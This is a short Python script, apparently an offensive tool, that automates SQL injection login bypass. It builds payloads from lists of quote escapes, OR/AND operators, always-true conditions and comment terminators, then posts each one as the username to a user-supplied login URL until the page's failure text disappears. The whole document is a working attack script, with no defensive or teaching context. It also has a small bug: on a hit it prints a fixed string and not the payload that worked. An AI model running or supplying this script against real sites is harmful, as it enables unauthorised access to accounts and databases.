#!/usr/bin/env python3

import itertools
import argparse
import requests

parser = argparse.ArgumentParser(description="HTTP POST brute-force tool")
parser.add_argument("--url", required=True, help="Target login URL")
parser.add_argument("--failed_string", required=True, help="String indicating a failed login")
args = parser.parse_args()

url = args.url
failed_string = args.failed_string

username = "admin"

# 1. Escape characters
escape_chars = [
    "'",
    '"',
    "`",
    "')",
    '")',
    "`)",
    "'))",
    '"))',
    "`))"
]

# 2. Boolean operators
operators = [
    "||",
    "or",
    "OR",
    "and",
    "AND"
]

# 3. True statements
true_statements = [
    "'1'='1'",
    "1=1"
]

# 4. Query endings
endings = [
    "#",
    "--",
    "-- -"
] 


session = requests.Session()

# Generate every possible combination & make the request
for escape, operator, statement, ending in itertools.product(
    escape_chars,
    operators,
    true_statements,
    endings
):
	
	injection = f"{username}{escape} {operator} {statement} {ending}"
	data = {
		"username": injection,
		"password": "doesntmatter"
	}

	response = session.post(url, data=data, timeout=10)

	if failed_string not in response.text:
		print(f"[+] Possible match: {username}:doesntmatter")
		break
